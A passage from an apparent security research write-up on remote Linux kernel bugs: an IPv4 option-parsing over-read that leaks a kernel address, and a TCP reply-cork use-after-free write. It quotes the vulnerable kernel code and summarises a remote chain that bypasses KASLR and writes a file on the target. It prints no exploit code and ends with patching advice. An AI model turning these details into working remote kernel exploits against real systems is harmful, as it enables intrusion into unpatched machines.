If EOL is placed after Record Route and CIPSO, \[47\] reads the byte after EOL as an option length and keeps advancing. In the tested case, the option scan eventually read beyond the `ip_options_rcu` object. A SYN-ACK built with the miscalculated option length leaked a kernel function address, from which the KASLR slide can be calculated. This bug requires the target to use the Smack LSM, so it is not broadly applicable.

## IPv4 TCP reply-cork use-after-free write (47dcc20a39d0)

TCP RST and ACK replies reuse a per-CPU socket. Before the fix, the code used `preempt_disable()` to prevent CPU migration, but the network bottom half on the same CPU could reenter that socket while a reply was being processed.

```rust
	preempt_disable(); // <=[48]
	ip_send_unicast_reply(*this_cpu_ptr(net->ipv4.tcp_sk),
			      skb, &TCP_SKB_CB(skb)->header.h4.opt,
			      ip_hdr(skb)->saddr, ip_hdr(skb)->daddr,
			      &arg, arg.iov[0].iov_len);
	[...]
	preempt_enable();

[...]

		if (!cork->opt) {
			cork->opt = kmalloc(sizeof(struct ip_options) + 40,
					    sk->sk_allocation);
			if (unlikely(!cork->opt))
				return -ENOBUFS;
		}
		memcpy(cork->opt, &opt->opt, sizeof(struct ip_options) + opt->opt.optlen); // <=[49]
```

At \[48\], bottom-half processing can still reenter the socket. While the first reply frees its option object in `ip_cork_release()`, a nested reply sees a `cork->opt` pointer that has not yet been set to NULL and skips allocation. With a 20-byte IPv4 Timestamp option, \[49\] writes 36 bytes, including the 16-byte `struct ip_options`, into the option object being freed.

## Conclusion

This chain bypasses KASLR using the IP-ID information leak in CVE-2019-10639 and remotely exploits the object-lifetime flaw caused by the request-option ownership race fixed by `c92e8c02fe66`. It links the dangling pointer left by IPv4 options, reply-option storage allocated from the same `kmalloc-64` cache, and a delayed RCU callback to create `/pwn` in the target’s root filesystem.

Separate analysis of `76f0dcbb5ae1a7` found a path from an out-of-order queue lifetime bug to a remote write and command execution through `run_cmd()`. I also found remotely triggerable paths in several other bugs. Together, these cases show that the symptoms recorded in patch messages alone are insufficient to understand the effects reachable through network input. Tracing object lifetimes and input paths before and after the patch commit was the core method of this research.

Web servers may be updated relatively often, but organizations need to check whether even one long-lived Linux box, such as an internal router, still runs a vulnerable kernel.
